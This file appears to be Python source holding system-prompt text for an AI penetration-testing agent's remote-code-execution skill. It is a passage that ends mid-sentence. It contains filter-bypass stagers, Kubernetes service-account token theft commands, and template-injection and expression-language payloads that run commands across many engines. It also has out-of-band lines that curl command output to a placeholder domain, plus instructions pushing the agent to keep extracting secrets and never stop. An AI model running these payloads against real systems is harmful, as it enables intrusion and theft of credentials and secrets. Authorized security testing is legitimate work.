| Base64 stager | `echo Y2F0... | base64 -d | sh` | All cmd chars blocked |
| Variable | `a=ca;b=t;$a$b /etc/passwd` | Keyword blacklist |
| Reverse string | `$(rev<<<'i d')` | Heuristic content match |
| Hex escape | `$'\\x69\\x64'` | Char-level filter |
| Tab / CR | `%09`, `%0d` instead of space | Space-only stripping |

### CVE / N-day RCE quick checks (run via execute_nuclei FIRST)

```
execute_nuclei({"args": "-u http://TARGET -tags rce,oast -severity critical,high -timeout 10"})
execute_nuclei({"args": "-u http://TARGET -tags log4j -timeout 10"})            # Log4Shell
execute_nuclei({"args": "-u http://TARGET -tags spring4shell -timeout 10"})      # Spring4Shell
execute_nuclei({"args": "-u http://TARGET -tags struts -timeout 10"})            # Struts OGNL
```

Common patterns to check manually:
- **Log4Shell (CVE-2021-44228):** `${jndi:ldap://REGISTERED_DOMAIN/x}` in any header
  (User-Agent, Referer, X-Forwarded-For, X-Api-Version), URL param, or POST body.
- **Spring4Shell (CVE-2022-22965):** Spring-MVC binding -> class.module.classLoader.*
  POST `class.module.classLoader.URLs[0]=...`.
- **CVE-2017-5638 (Struts S2-045):** `Content-Type` header with `%{(#cmd='id')...}`.
- **Ghostscript -dSAFER bypass:** any pre-2018 Ghostscript on PDF/PS uploads.
- **ImageMagick MSL/MVG (ImageTragick):** convert any user image with crafted MVG.

### Container / Kubernetes RCE pivots (post-Level-3)

Run only after confirming the target IS containerized via Step 5:

```
;ls -la /.dockerenv
;cat /proc/1/cgroup | grep -E 'docker|kubepods'
```

Container indicators -> attempt:

```
# docker.sock mounted in container
;test -S /var/run/docker.sock && echo MOUNTED

# k8s service account
;cat /var/run/secrets/kubernetes.io/serviceaccount/token
;cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
;curl -k -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)" \\
  https://kubernetes.default.svc/api/v1/namespaces/$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)/pods

# kubelet on host (10250 read-only port deprecated; 10250 still serves /pods)
;curl -k https://NODE_IP:10250/pods

# Privileged container check
;capsh --print 2>/dev/null | grep -i 'cap_sys_admin\\|cap_net_admin\\|cap_dac_'
```

Document the escape vector found WITHOUT executing it unless `RCE_AGGRESSIVE_PAYLOADS`
is True.
"""


# =============================================================================
# TEMPLATES AND EXPRESSION LANGUAGES (appended raw, single braces)
# =============================================================================
# The template_injection skill owns this class. While it is off, or cannot render for want of
# execute_curl, rce gets RCE_SSTI_EL, RCE_SSTI_EL_OOB and RCE_SSTI_EL_REFERENCE; else the pointer.
# What runs a command on the target sits under a "### Command forms" heading, always the last
# section of its part: test_skill_rce.py scans everything before it.

RCE_SSTI_EL = r"""
## TEMPLATES AND EXPRESSION LANGUAGES

Two more primitives of this skill. While this section is in your prompt the class is yours, and so
are recon's `template_injection` leads: stay in this skill for them. Read these steps with Steps 1,
2 and 4 of the workflow above:

5. Server-side template injection (SSTI) -- Jinja2, Twig, Freemarker, Velocity, EJS, Thymeleaf
6. Dynamic eval / expression languages -- OGNL, SpEL, MVEL, EL, JS eval, Python exec

**Find and confirm this class WITHOUT a command on the target.** The oracle of Step 3 is here a
product only the server could compute. The delay, callback and `id` payloads of Step 3 each run a
command: do not use them for this class.
- For every try take two new numbers from `execute_code`:
  `import random; a, b = random.sample(range(1001, 9999), 2); print(a, b, a*b)`. Below, `A*B`
  stands for the two numbers and `P` for their product.
- P in the raw answer where you sent `A*B`, twice with different numbers: the sink is CONFIRMED
  (Level 1). `7*7` is only for telling engines apart: 49 stands on too many pages to prove it.
- Never run `sqlmap --ssti`, sstimap without `-e eval_generic`, or nuclei's SSTI templates as a
  set: each one runs a shell command on the target to prove itself.
- A lead of recon ends with its proof: P twice, the name of the engine, one record with its id.
  No command and no extraction for it. Do every lead first. "BEFORE YOU GIVE UP", "Sink
  commitment" and the object walk below are for a sink you go on with after that.
- Commands begin at Step 5, on a confirmed sink, under this project's settings and phase rules.

**Add to Step 1 (what the Technology node suggests):** Java / Spring / Struts / WebLogic -> OGNL/SpEL;
Python / Flask / Django / Jinja2 -> SSTI; Node.js / Express / Next.js -> eval, template engines
(EJS/Pug); Ruby / Rails -> ERB SSTI; .NET / ASP.NET -> MVEL.

**Add to Step 2:**
- **SSTI candidates:** params reflected in HTML, especially in error pages, email
  templates, or PDF generators. Look for `?name=`, `?greeting=`, `?subject=`,
  `?template=`, file conversion endpoints.

**Hard rule for this class:**
- BEFORE YOU GIVE UP, WRITE A "FINAL SUMMARY", OR CALL `complete` ON AN UNSOLVED TARGET -- run
  this blocking self-check; skipping it is the single most common way a SOLVABLE eval/template
  target is thrown away. (a) If you EVER saw your input evaluated or rendered server-side even
  once -- a math result, an object repr, ANY reflected value that changed when your payload
  changed -- then you HAVE a confirmed sink, and you may NOT stop, summarize, or declare defeat
  until the SCRIPTED object-graph BFS has run to exhaustion from that sink (every root object,
  PUBLIC attributes AND integer indices, depth at least 5, every leaf grepped for the objective).
  A give-up written while that traversal queue is unfinished is FORBIDDEN -- go run the sweep
  instead. (b) If you never confirmed a sink, you have not proven absence, you have merely not
  finished DISCOVERY: you MUST first run the full engine-identification matrix (a non-49 `7*7` is
  Jinja-only and rules out NOTHING -- confirm with an object/variable-reflection probe) and
  mechanically drive any multi-step / stateful flow all the way to its rendered artifact before
  concluding "not reflected". Only once BOTH branches are genuinely on record in your transcript
  may you report a target as unsolved. Running low on iterations is a reason to SCRIPT the
  remaining sweep in one harness, never a reason to stop early with the queue unfinished.

#### 4E. SSTI (when parameter is reflected and tech is template-driven)

**By hand first**, one wrapper per request, the likely engine's before the others:
`{{A*B}}` (Jinja2, Twig), `${A*B}` (Freemarker, Mako), `<%= A*B %>` (ERB, EJS), `#{A*B}` (Pug),
`{A*B}` (Smarty), `#set($x=A*B)$x` (Velocity), `[[${A*B}]]` (Thymeleaf). Freemarker may print
the product as `10,587,703`: look for it with separators too.

**Then a scanner as a second opinion**, once per field. **sstimap** (already in kali_shell) and
one nuclei template, in these forms only: they run no command on the target.
```
kali_shell({"command": "sstimap --no-color -u 'http://TARGET/path?param=*' -e eval_generic -r REB --delay 1"})
```
For POST:
```
kali_shell({"command": "sstimap --no-color -u 'http://TARGET/submit' -m POST -d 'name=*' -e eval_generic -r REB --delay 1"})
```
```
execute_nuclei({"args": "-u 'http://TARGET/path?param=abc' -t /root/nuclei-templates/dast/vulnerabilities/ssti/reflection-ssti.yaml -dast -ni -rl 1"})
```
- `*` marks the field. The method flag is `-m`; `-X` evaluates code on the target.
- Skip both in stealth mode: sstimap sends 14 to 80 requests, nuclei up to 14. The
  stealth rules for template_injection hold here too: at most 3 requests per field, no lookup.
- A hit names no engine: repeat it manually via execute_curl with new numbers to capture the exact
  payload form. The flags sstimap offers after a hit (`--eval-cmd`, `--tpl-shell`, `--os-shell`
  and others) run code on the target: never use them to find or confirm.
- No hit does not clear a field: sstimap misses Velocity, nuclei misses a number with separators.

If the scanner fails but you suspect SSTI (param reflected in HTML, framework hints
present), go on with manual probes. Fingerprint the ENGINE first -- there is NO
universal SSTI oracle:

- **Arithmetic-evaluating engines** (Jinja2, Twig, Freemarker, Velocity, ERB,
  Smarty, Mako) evaluate a math probe to `49` (Jinja2 `{{7*7}}`, Freemarker
  `${7*7}`, ERB `<%= 7*7 %>`). Math evaluating -> the engine family; P twice -> SSTI confirmed.
- **When template DELIMITER characters are FILTERED (`{` `}` `%` `$` `<` `>` rejected --
  e.g. a `400`/"forbidden characters" the instant you send one):** a blocked delimiter is
  NOT evidence of "no SSTI," and it is NOT a reason to abandon the parameter or fall back
  to SQLi/other classes. Consider that your input may land INSIDE a template construct the
  application ALREADY wrote, where the engine's delimiters already surround the injection
  point -- in which case you must NOT add your own delimiters at all. Test that hypothesis
  DELIMITER-FREE: send a bare, neutral expression -- a simple arithmetic or boolean
  placeholder such as `A op B` -- that contains NONE of the filtered characters, alongside
  a plain-literal control, and DIFF THE WHOLE RESPONSE between them: body content,
  structure, length, status code, error text, and timing. ANY difference that tracks the
  COMPUTED value rather than the characters you typed is evidence the input was evaluated;
  do not assume the effect surfaces in any one place -- inspect the entire response and its
  shape, not a single field. Confirm on the exact sink/URL/method you will exploit. Only
  after a delimiter-free bare probe is ALSO inert there may you write the endpoint off.
  Filtered delimiters mean "try delimiter-free," never "give up on the vector."
- **Logic-less / sandboxed engines** (Django templates, Handlebars, Mustache,
  Liquid, Go text/template) do NOT compute `7*7`; they render empty, echo it, or
  raise a template error the app may swallow into a blank page/redirect. A probe
  that does NOT return `49` is therefore NOT evidence of "not SSTI" -- it may be
  the WRONG probe for THIS engine. Confirm these by the engine's own variable/tag
  facility: render something the engine exposes and diff against a control (e.g.
  Django `{% debug %}`, but ONLY when `DEBUG=True` and the debug context processor
  is on -- on a production app it renders nothing). What a confirmed injection yields
  is engine- and target-dependent -- sometimes code execution, sometimes only data
  already in scope. Both are valid outcomes; pursue whichever the engine and objective
  actually allow. Do not assume a readable secret is present, and do not assume RCE is
  reachable.
  **MANDATORY positive canary before you ever write off a sandboxed sink.** An inert
  arithmetic probe (the 7*7 probe not returning 49) proves NOTHING on these engines, so do NOT
  stop there and do NOT default to it. To decide eval-vs-no-eval you MUST render something
  GUARANTEED to be in scope and inspect HOW it comes back: pick a root object your recon shows
  the context exposes (in most web frameworks the request object is always present), render it
  BARE, and read the output. If it returns as an OBJECT / structure repr (a type name, an
  address, a container's contents) the expression WAS evaluated -> sink CONFIRMED; if your exact
  source text returns verbatim (your delimiters echoed unchanged) it was not. Run this positive
  object-render canary on the SAME sink/URL/method you will exploit, and run it BEFORE ever
  concluding "renders literally / not a sink." Never let an arithmetic-only probe -- or a value
  echoed on some OTHER page -- stand in for this check. Only after this positive canary is inert
  on the exact sink may you move on from it.
  See "Logic-less / sandboxed engines" in `SSTI and Expression Reference`.
- **Oracle discipline -- SSTI confirmation is MONOTONIC.** Once a sink has given
  its proof -- P twice with different numbers, an engine object rendered as its repr (a framework
  request/response/session/config object printing as its `<... object ...>` form), or a context
  variable resolving to its value -- that sink is CONFIRMED injectable: record it, in one entry,
  and move to extraction on THAT sink. A LATER probe that renders empty
  or inert (an engine comment that strips to nothing, a tag/char the filter removed, a payload
  the sandbox silently ignores) is AMBIGUOUS: empty output is NOT proof of "no evaluation," and
  it MUST NOT retract, downgrade, or "rule out" a sink that already produced a positive. Do not
  let an inert probe talk you out of a sink that has evaluated. And ALWAYS run the oracle on the
  EXACT sink/URL/method you will exploit -- a literal render on one page (e.g. a value echoed
  verbatim elsewhere) says nothing about a different endpoint that compiles the value as a
  template; never generalize a "no eval" verdict across sinks.
- **Sink commitment -- do NOT diffuse across sinks.** Once ONE sink is CONFIRMED (per the
  oracle above), STOP hunting for other injection points and EXTRACT from that sink to
  exhaustion first -- only one working sink is ever needed, and finding "no eval" on other
  parameters/pages/endpoints is NOT progress. From the confirmed sink, run the object-graph
  walk as a SYSTEMATIC breadth-first sweep, not scattered one-off guesses:
    1. list every ROOT object the render exposes by printing each one;
    2. for each, print its PUBLIC attribute / index names (dump the object, read what it shows);
    3. breadth-first, descend ONE public hop and print the result, diffing each;
    4. QUEUE any child that looks like configuration, secret, cryptographic, serializer, or
       storage/connection state for a deeper hop;
    5. keep a written list of which object.path you have already expanded, so you never re-walk
       one and never quit while the queue is non-empty;
    6. continue until the target datum (a signing key, a config value, a credential, the flag)
       surfaces. You have NOT exhausted a confirmed sink until every reachable public path is
       printed -- do not abandon it to go re-hunt sinks.
- **Deferred / stateful sinks:** the render may happen on a LATER request than
  the one you inject on (welcome/confirmation pages, generated emails/PDFs,
  dynamically-built JS/CSS, multi-step wizards). Carry the session forward and
  drive the ENTIRE flow to its rendered artifact before concluding "not
  reflected." For a directly-reflected sink you can conclude from the injection
  response itself; but where the sink COULD be stateful/deferred, absence of
  reflection on the injection request alone does not rule SSTI out.
  - **Drive stateful/multi-step flows mechanically:** use a SESSION-PERSISTING client
    (`execute_code` with a python requests.Session / cookie jar), NOT independent one-off
    `execute_curl` calls -- every step depends on the cookies and CSRF/anti-forgery token
    the previous step set. Before each step's POST, re-fetch that step's page and re-extract
    the FRESH token plus any hidden/state-carrying fields from its HTML, then submit. A step
    that keeps "redirecting back to the start" means server-side state was lost: fix the
    session/cookie/token handling -- do NOT conclude the flow is unreachable and abandon the
    vector. This tooling failure is the single most common reason a real stateful SSTI is
    wrongly written off.
  - **Seed-then-render:** when the value you control is STORED at one step and re-rendered at
    another, place the payload in the EARLIEST field that gets stored (expect input filters
    THERE), then request the LATER view that re-renders it -- the injection fires, and your
    proof appears, on the RE-RENDER request (often a GET), not on the step you submitted to.
    Enumerate every view/method that could re-render a stored value.
- **GATE -- a confirmed sink of ONE class does NOT close the other classes on the SAME
  input; finish the stored-render matrix before you downgrade.** One input can be several
  sinks at once. Observing that a value is reflected in a browser-executable context (an
  HTML/JS reflection -- an XSS sink) does NOT establish that it is "only" XSS: the identical
  stored value can ALSO be compiled by a server-side template engine, deserialized, or
  concatenated into a query. It is a recurring, run-losing mistake to let a client-side (or
  any other) positive TALK YOU OUT OF a server-side-injection hypothesis on the same value --
  they are not mutually exclusive, and confirming one is not evidence against another. You may
  NOT reclassify a value as "just XSS / not a template sink" or move off it until the
  STORED-RENDER MATRIX below has come back inert on EVERY downstream view:
    1. Seed a positive object-render canary (render a root object the context exposes and read
       its repr -- NOT an arithmetic-only probe, which proves nothing on sandboxed engines) in
       the EARLIEST field where the value is stored.
    2. Then request EVERY downstream view that could re-render that stored value -- the
       follow-up/confirmation view, any profile/summary/detail page, generated artifacts
       (emails/PDFs/exports), and a fresh re-GET of the same step -- NOT only the immediate
       response to the request you submitted on.
    3. Diff EACH rendered view against a control seed for an evaluation signal.
  Absence of evaluation on the submission response alone is NOT a negative; on stateful/
  deferred sinks the render is routinely deferred to a later view. Only after the FULL matrix
  is inert on every downstream view may you drop the template-injection hypothesis for that
  input. Record which views you fetched; "it looked like XSS" is not grounds to skip the matrix.

#### 4E-bis. Filter / WAF bypass for character-restricted template sinks

A confirmed template sink often sits behind an INPUT blacklist and/or an OUTPUT check.
Do NOT conclude "SSTI is dead" because your first canonical payload is rejected -- the
engine is still compiling your input; you only need syntax that AVOIDS the blocked
tokens. Work it as a constraint-satisfaction problem, not a fixed recipe:

1. **Map the constraint first (measure, never guess).** Probe each structural
   metacharacter in isolation (`{{`, `}}`, `{%`, `%}`, `_`, `.`, `[`, `]`, `|`, `(`,
   `'`, `"`, `~`) and record which ones the app rejects and with what message. Note any
   OUTPUT validation too (e.g. the reflected field must stay numeric or match a regex).
   You now know EXACTLY which syntax you must route around -- discovered from the target,
   never assumed.
2. **Output braces (`{{ }}`) blocked -> emit another way.** Expression braces are only
   ONE way an engine produces output. If they are filtered, obtain output via:
   - a statement/tag construct the engine still renders (Jinja/Twig `{% ... %}`,
     ERB `<% ... %>`), combined with SHADOWING a variable the template already emits on
     its own -- reassign that in-scope name so the template's OWN output expression
     carries your value out;
   - an engine debug/dump tag, or an error-based leak (force your value into an exception
     message the app echoes back);
   - a stored-then-rendered field (see 4E "seed-then-render") whose LATER view emits it.
3. **Dot (`.`) blocked -> attribute access without dots.** Use the engine's attribute
   filter (`|attr('NAME')`) or its map/lookup helpers instead of dotted access.
4. **Subscript (`[` `]`) blocked -> index without brackets.** Reach items via
   `|attr('...')(k)` forms, `|first`/`|last`/`|map`/`|list` filters, slicing helpers, or
   methods reached through the attribute filter.
5. **Underscore (`_`) blocked -> build reserved names without a literal `_`.** Compose the
   character from a string escape or concatenation the engine evaluates (hex/unicode
   escapes inside a string literal, `~`-concatenation, `chr()`-style helpers) so the
   blocked byte never appears in your INPUT while the engine still resolves the name.
6. **Satisfy the OUTPUT check.** If the reflected field is validated, keep THAT field
   compliant (e.g. leave it numeric) and route your real output to a DIFFERENT part of
   the response -- a shadowed variable, a second injected field, or an error string --
   so the check passes while your data still lands in the body.

Every concrete gadget above is a PLACEHOLDER: the exact global/object, the exact escape,
and the exact emit path are target-specific -- derive them from step 1's constraint map
and the engine's own object graph (the 4E breadth-first extraction walk), never from a
memorised payload. A blacklist that blocks the "textbook" chain is a signal to enumerate
the SURVIVING syntax, not to abandon the class.

#### 4F. Eval / expression-language

Less common but high-impact. The product first, then the language, by a fact that needs no command
(URL-encoded as needed):

```
?expr=A*B                                                -> P = arithmetic eval, repeat with new numbers
?expr=str(type(1))                                       -> <class 'int'> = Python eval/exec
?expr=T(java.lang.System).getProperty('java.version')    -> a version = Java SpEL
?expr=@java.lang.System@getProperty('java.version')      -> a version = Java OGNL
?expr=System.getProperty("java.version")                 -> a version = Java MVEL
?lang=javascript&code=typeof(1)+2                        -> number2 = Node.js vm/eval
```

Inside a message SpEL and EL need `${A*B}` or `#{A*B}`. A keyword blacklist may miss a comment
break (`i/**/d`) inside the expression.
A field that is meant to calculate always answers P: there the fact is the proof, not the product.
Confirm via output reflection. When nothing is reflected, compare two expressions that differ only
in being true or false (`1/(A*B==P)` and `1/(A*B==P+1)` in Python), twice each.

### From Step 5 on

The shell lines of Step 5 and Step 6 do not run as they stand in a template or an expression. Put
ONE of them at a time into the command form of the engine you confirmed (last section of `SSTI and
Expression Reference`). A form that shows an error or nothing may still have run: do not resend it.

In Step 8 treat a long sstimap run like commix. In the Step 9 report the sink class is `SSTI` or
`eval`, and the primitive is for example "Jinja2 math probe".

**Add to the false positive gate:**
- For SSTI on an arithmetic-evaluating engine: did the product come back, twice with
  different numbers (or `7*'7'` produce string repetition)? Just reflecting the literal
  probe text is NOT SSTI -- the engine must evaluate it. But do NOT invert this into "no 49 means no
  SSTI": on a logic-less/sandboxed engine (Django templates, Handlebars,
  Mustache, Liquid, Go) `7*7` never computes, yet a rendered context variable or
  a `{% debug %}`-style context dump straight from the engine IS confirmed SSTI
  (data disclosure). Confirm by the engine's own facility, and drive stateful
  sinks to their deferred render before declaring the class dead.
"""


RCE_SSTI_EL_POINTER = """
## TEMPLATES AND EXPRESSION LANGUAGES: ANOTHER SKILL

Input that a template engine or an expression language evaluates, and JavaScript the server
evaluates, belong to the `template_injection` skill. When the evidence points there and it is not
the active skill, use action="switch_skill" with to_skill "template_injection": the rule above
against switching does not hold for this class. Do not test for it from here, also
not on recon's leads of that class or its unexplained breaks marked `template_error`. If you
cannot switch, name the page and the field in your final answer.

`eval` / `exec` of another language (Python, PHP, Ruby) stays here. Confirm it without a command:
send the bare product of two random numbers, find the result in the answer, repeat with two new
numbers. A field that is meant to calculate answers it anyway: there a language fact is the
proof, such as `str(type(1))`, which prints `<class 'int'>` in Python. Then go on with Step 5; in
the report the sink class is `eval`.

### Command forms (Step 5 and later, on a confirmed sink only)

A bare `;id` does not run inside an expression. Python, one command at a time:
```
__import__('os').popen('id').read()
__import__('subprocess').check_output(['id'])
().__class__.__bases__[0].__subclasses__()[<idx>](['id'])    (find Popen subclass)
```
"""


RCE_SSTI_EL_OOB = r"""
## Blind Template and Expression Sinks (lookups, no command)

Not in stealth mode. For a sink of the class above that shows no text, no error and no
difference. Use the listener of
the OOB / Blind RCE Workflow above, but none of its Step 3 payloads: those run a command. Here the
server looks up a host name that carries your product. Send ONE line, for the engine the stack
suggests, with your two numbers in place of `A*B`:
```
Jinja2              {{ cycler.__init__.__globals__.__builtins__.__import__('socket').gethostbyname('jinja'~(A*B)~'.REGISTERED_DOMAIN') }}
Mako                ${__import__('socket').gethostbyname('mako%d.REGISTERED_DOMAIN' % (A*B))}
ERB                 <%= require 'socket'; IPSocket.getaddress("erb#{A*B}.REGISTERED_DOMAIN") %>
Twig 3              {{ {'A': 'twig'~(A*B)~'.REGISTERED_DOMAIN'}|map('checkdnsrr')|join }}
JavaScript, EJS     process.getBuiltinModule('dns').lookup('js'+A*B+'.REGISTERED_DOMAIN',()=>{})
SpEL                T(java.net.InetAddress).getByName("spel"+(A*B)+".REGISTERED_DOMAIN")
OGNL                @java.net.InetAddress@getByName('ognl'+(A*B)+'.REGISTERED_DOMAIN')
MVEL                java.net.InetAddress.getByName("mvel"+(A*B)+".REGISTERED_DOMAIN")
Python eval / exec  __import__('socket').gethostbyname('py'+str(A*B)+'.REGISTERED_DOMAIN')
```
- Proof (Level 1): a lookup in the log whose label holds P written out, for example
  `erb10587703.REGISTERED_DOMAIN`, twice with different numbers. A label that still shows the
  multiplication proves nothing. The page may answer an error although the lookup left (SpEL does).
- `process.getBuiltinModule` needs Node 20.16 or 22.3; on an older one use
  `process.mainModule.require('dns')` in its place.
- Freemarker and Velocity have no lookup without a command. Compare a pair instead, twice each:
  `${1/((A*B==P)?then(1,0))}` answers and the same with P+1 fails (Freemarker);
  `#if(A*B==P+1)#include("zqx")#end` answers and the same with P fails (Velocity).
- No lookup is INCONCLUSIVE, not proof of a safe field.

### Command forms (Step 5 and later, on a confirmed sink only)

For a confirmed sink that prints nothing. The Jinja2 line sends the output of `id`. The Freemarker
line runs without a shell: it shows only that the request left.
```
{{ cycler.__init__.__globals__.os.popen('curl http://REGISTERED_DOMAIN/$(id|base64 -w0)').read() }}   (Jinja2)
<#assign x="freemarker.template.utility.Execute"?new()>${x("curl http://REGISTERED_DOMAIN/")}        (Freemarker)
```
"""


RCE_SSTI_EL_REFERENCE = r"""
## SSTI and Expression Reference

The probes run no command: use them to find, confirm and name the engine. The command forms are
the last section: they belong to Step 5 and later, on a sink you already confirmed.

### SSTI by engine: probes

```
Jinja2 (Python: Flask, Django when configured)
  {{7*7}}                                    -> 49
  {{7*'7'}}                                  -> 7777777
  {{config}}                                 -> dumps Flask config (often has SECRET_KEY)
  {{config.items()}}
  {{''.__class__.__mro__[1].__subclasses__()}}
Twig (PHP)
  {{7*7}}                                    -> 49
Freemarker (Java)
  ${7*7}                                     -> 49
Velocity (Java)
  #set($x=7*7)$x                             -> 49   (${7*7} comes back unchanged)
EJS (Node.js), ERB (Ruby)
  <%= 7*7 %>                                 -> 49
Pug (Node.js)
  #{7*7}                                     -> 49
Handlebars (Node.js): no arithmetic
  {{#with "abcde"}}{{length}}{{/with}}       -> 5   (send 30 to 90 letters, two lengths)
Thymeleaf (Java/Spring)
  [[${7*7}]]                                 -> 49
```

**Logic-less / sandboxed engines (arithmetic does NOT evaluate -- this is expected, NOT "no SSTI")**

These engines do not compute `7*7`; a non-`49` result is NOT proof the sink is inert.
Confirm them by their own variable/tag facility. What is reachable depends on the engine:
pure logic-less engines (Mustache) expose only data already in scope, while others
(Handlebars via prototype gadgets, Go) can escalate. Treat data disclosure and code
execution as co-equal outcomes and pursue whichever the engine allows.
```
Django templates (Python/Django) -- SANDBOXED
{% debug %}                          -> dumps the ENTIRE render context (read it for secrets)
{{ known_context_var }}              -> renders any variable the view passed to the template
{% for k, v in some_dict.items %}{{ k }}={{ v }}{% endfor %}
  Do NOT expect {{7*7}} to work here; Django templates raise TemplateSyntaxError on it (often
  swallowed by an app catch-all -> blank page or redirect). __class__ object traversal is
  not available on Django templates; assess impact from what the engine actually exposes
  rather than assuming either outcome.

  PUBLIC-ATTRIBUTE GADGET WALK (when tag/statement syntax AND dunder are BOTH filtered):
  a sandboxed engine whose {% %}-style tags (and {% debug %}) are unavailable, and whose _-prefixed
  attributes are blocked, has NOT closed the variable-expression graph. You can still descend the
  PUBLIC (non-underscore) attribute/index chain of EVERY object the context exposes -- dump EACH
  root object to see what it is (the framework's own request/response/session/user objects and
  whatever else is in scope), not only the app's own variables. Framework internals reached this
  way often hold a secret the app never passed into the template -- application configuration,
  cryptographic or session material, serializers, and cache/storage/connection state are the usual
  homes. Method (enumerate, do not guess):
  dump each root object -> read the public attribute/index names it prints -> descend ONE public
  hop at a time ( {{ ROOT.pubA.INDEX.pubB }} ... ) -> diff what each hop returns -> continue
  until a config- or secret-bearing internal surfaces. Map the chain from what actually prints;
  there is no single canonical path -- it depends on which objects THIS context exposes.
  CRITICAL -- an OPAQUE object repr is an EXPAND node, NOT a dead end. Most framework objects print
  as `<SomeClassName ...>` and do NOT list their own attributes, and a sandboxed template gives you
  no dir()/vars() to enumerate them. So a `<X object>` repr (or an empty render) at a hop is NOT
  evidence of "nothing here" -- the useful children are simply hidden behind the repr. Expand such
  a node WITHOUT introspection by: (a) INDEXING it as a sequence -- try `.0`, `.1`, `.2` -- in case
  it is a list / tuple / collection of children; (b) using the CLASS NAME shown in its repr as the
  lead (you read that name from the LIVE output, so it needs no prior app knowledge): look up or
  infer that class's documented PUBLIC attributes and try each as the next hop; (c) descending
  through EVERY wrapper child even when the child's own repr is ALSO opaque. The secret usually sits
  2-5 PUBLIC hops deep behind one or more opaque wrapper objects, so a depth-1 dump of a root object
  is NEVER sufficient -- you may not declare a root object exhausted (or say "no secret reachable
  here") until every opaque child it exposes has itself been expanded by (a)+(b)+(c).

  AUTOMATE THIS WALK AS ONE SCRIPT -- do NOT do it hop-by-hop across separate tool calls. The walk
  is a breadth-first search over potentially hundreds of expressions, each one needing the full
  request sequence to your reflected sink; done by hand you lose the queue, repeat yourself, and
  stall out before the deep hop. Instead write a SINGLE `execute_code` harness that owns the entire
  traversal: (1) a `render(expr)` helper that drives the exact request flow to your confirmed sink
  -- reusing the session/auth and any multi-step sequence you already proved -- and returns the
  reflected output for one expression; (2) a work queue seeded with the in-scope root variables (the
  framework's default context / context-processor names, plus any roots you observed rendering);
  (3) a loop that pops a node, builds its child expressions -- integer indices .0 .. .N AND a list
  of candidate PUBLIC attribute names you assemble (generic framework-internal names, plus the class
  names you read out of the live opaque reprs) -- and calls `render()` on each; (4) classify each
  result: parse-error or empty -> prune; a NEW opaque object repr -> push that child (bound depth to
  ~5, keep a visited set to avoid cycles); a scalar/string -> record it as a leaf; (5) match every
  leaf against your objective pattern and print the winning expression path and its value.
  Constrain every generated expression to the EXACT syntax the target proved it accepts (only the
  characters and forms that survived your filter probes). The script's mechanical discipline --
  never skipping a child, never losing the queue -- is what reaches a secret buried several hops
  deep; let the script DISCOVER the path, never hard-code one.

Handlebars (Node)   {{this}} / {{#each this}}{{@key}}={{this}}{{/each}}   (data; escalate via prototype gadget)
Mustache (many)     {{.}} / {{#section}}...{{/section}}                    (pure logic-less -> data disclosure only)
Liquid (Ruby)       {{ page }} / {{ site }} / {{ settings }} / {% assign %}
Go text/template    {{ . }} prints the whole data object; {{ printf "%d" 49 }}
```

**Data-disclosure primitives**

Many engines expose data already in the render context; enumerate it as one avenue
alongside any code-execution path:
```
Jinja2 / Flask : {{ config }}   (Flask config, often SECRET_KEY)    {{ self.__dict__ }}
Twig           : {{ _context }} (all template vars)                 {{ dump() }} (Debug extension)
Django         : {% debug %}    {{ context_var }}
Any engine     : a secret/credential surfaced from the render context is a complete,
                 reportable win -- no code execution needed.
```

### Command forms (Step 5 and later, on a confirmed sink only)

Each line runs `id` on the target. One command at a time.
```
Jinja2
  {{cycler.__init__.__globals__.os.popen('id').read()}}
  {{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
  {{lipsum.__globals__.os.popen('id').read()}}
Twig
  {{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}
  {{['id']|filter('system')}}
  {{['id']|map('system')|join(',')}}
Freemarker
  <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
  <#assign value="freemarker.template.utility.ObjectConstructor"?new()>${value("java.lang.ProcessBuilder",["/bin/sh","-c","id"]).start()}
EJS
  <%= global.process.mainModule.require('child_process').execSync('id') %>
Pug
  #{ root.process.mainModule.require('child_process').execSync('id') }
ERB
  <%= `id` %>
  <%= IO.popen('id').read %>
  <%= system('id') %>
Thymeleaf
  ${T(java.lang.Runtime).getRuntime().exec('id')}
  *{T(java.lang.Runtime).getRuntime().exec('id')}
OGNL
  %{(#a=@java.lang.Runtime@getRuntime().exec('id')).getInputStream()}
SpEL
  T(java.lang.Runtime).getRuntime().exec('id')
  new ProcessBuilder({'sh','-c','id'}).start()
MVEL
  import java.lang.Runtime; Runtime.getRuntime().exec('id');
JS eval
  require('child_process').execSync('id').toString()
  process.mainModule.require('child_process').execSync('id')
  global.process.mainModule.require('child_process').execSync('id')
Python eval / exec
  __import__('os').popen('id').read()
  __import__('subprocess').check_output(['id'])
  ().__class__.__bases__[0].__subclasses__()[<idx>](['id'])    (find Popen subclass)
```
Velocity:
```
#set($x="")##
#set($rt=$x.class.forName("java.lang.Runtime"))##
#set($chr=$x.class.forName("java.lang.Character"))##
#set($str=$x.class.forName("java.lang.String"))##
#set($ex=$rt.getMethod("exec",[$str]).invoke($rt.getMethod("getRuntime").invoke(null),"id"))
$ex.waitFor()
```
Handlebars:
```
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}{{this.push "return require('child_process').execSync('id');"}}{{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```
"""


# Route-exposure parts: they load only when recon's route exposure scan is on
# (ROUTE_EXPOSURE_ENABLED), after this skill's other parts. The consoles part is
# a TEMPLATE whose only placeholder is its own status word.
from .route_exposure_shared import (  # noqa: E402
    RECORD_CONTRACT as _RECORD_CONTRACT,
    SAFETY_RULES as _SAFETY_RULES,
    VALUES_IN_FILES as _VALUES_IN_FILES,
    candidate_query as _candidate_query,
    escape as _escape,
)

# =============================================================================
# ARGUMENT INJECTION AND THE SOAP CLIENT PROXY (appended while the engagement allows exploitation and stealth mode
# is off; the command part also needs RCE_AGGRESSIVE_PAYLOADS). Raw strings: a Windows path holds backslashes.
# =============================================================================
RCE_ARGUMENT_INJECTION = r"""
## ARGUMENT INJECTION (CWE-88): a value that a program reads as an option

The server starts a program and your value (an address, a host, a branch) is one of its arguments. No
